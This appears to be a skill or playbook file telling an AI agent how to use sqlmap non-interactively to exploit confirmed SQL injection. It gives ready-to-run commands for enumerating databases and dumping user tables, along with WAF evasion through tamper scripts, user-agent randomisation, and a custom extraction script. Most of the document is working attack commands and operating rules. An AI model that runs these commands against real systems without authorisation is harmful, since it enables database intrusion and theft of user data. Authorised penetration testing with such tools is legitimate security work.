---
name: sqlmap
description: "Non-interactive sqlmap request-file injection and DBMS tuning. Use when automating confirmed SQLi exploitation."
---

# sqlmap CLI Playbook

Official docs:
- https://github.com/sqlmapproject/sqlmap/wiki/usage
- https://sqlmap.org

Canonical syntax:
`sqlmap -u "<target_url_with_params>" [options]`

High-signal flags:
- `-u, --url <url>` target URL
- `-r <request_file>` raw HTTP request input
- `-p <param>` test specific parameter(s)
- `--batch` non-interactive mode
- `--level <1-5>` test depth
- `--risk <1-3>` payload risk profile
- `--threads <n>` concurrency
- `--technique <letters>` technique selection
- `--forms` parse and test forms from target page
- `--cookie <cookie>` and `--headers <headers>` authenticated context
- `--timeout <seconds>` and `--retries <n>` transport stability
- `--tamper <scripts>` WAF/input-filter evasion
- `--random-agent` randomize user-agent
- `--ignore-proxy` bypass configured proxy
- `--dbs`, `-D <db> --tables`, `-D <db> -T <table> --columns`, `-D <db> -T <table> -C <cols> --dump`
- `--flush-session` clear cached scan state

Agent-safe baseline for automation (non-blocking techniques first):
`sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU --level 2 --risk 1 --threads 3 --timeout 10 --retries 1 --random-agent`

Common patterns:
- Baseline injection check (Boolean/Error/Union — avoids server stalls):
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU --level 2 --risk 1 --threads 3`
- POST parameter testing:
  `sqlmap -u "https://target.tld/login" --data "user=admin&pass=test" -p pass --batch --technique=BEU --level 2 --risk 1 --threads 3`
- Form-driven testing:
  `sqlmap -u "https://target.tld/login" --forms --batch --technique=BEU --level 2 --risk 1 --random-agent`
- Enumerate DBs:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU --dbs`
- Enumerate tables in DB:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU -D appdb --tables`
- Dump selected columns:
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --technique=BEU -D appdb -T users -C id,email,role --dump`

Critical correctness rules:
- Always include `--batch` in automation to avoid interactive prompts.
- Always start with `--technique=BEU --threads 3` (Boolean, Error, Union). Do **not** include time-based (`T`) or stacked (`S`) on the first pass: time-based sleep payloads stall single-threaded servers and trigger `ReadTimeout` failures across concurrent sibling agents.
- Once UNION column count or error reflection is confirmed, prefer direct targeted schema/table queries (`information_schema`, `pg_catalog`, `sqlite_master`) via a `/tmp/sqli_extract.py` script over slow blind enumeration.
- Keep target parameter explicit with `-p` when possible.
- Use `--flush-session` when retesting after request/profile changes.
- Start conservative (`--level 1-2`, `--risk 1`) and escalate only when needed.

Usage rules:
- Keep authenticated context (`--cookie`/`--headers`) aligned with manual validation state.
- Prefer narrow extraction (`-D/-T/-C`) over broad dump-first behavior.
- Do not use `-h`/`--help` during normal execution unless absolutely necessary.

Failure recovery:
- If `BEU` fails to detect or extract after manual checks indicate SQLi, escalate carefully to time-based as a last resort: `--technique=T --time-sec 2 --threads 1` (single-threaded, short sleep).
- If results conflict with manual testing, rerun with `--flush-session`.
- If blocked by filtering/WAF, reduce `--threads` and test targeted `--tamper` chains.
- If initial detection misses likely injection, increment `--level`/`--risk` gradually.

If uncertain, query web_search with:
`site:github.com/sqlmapproject/sqlmap/wiki/usage sqlmap <flag>`
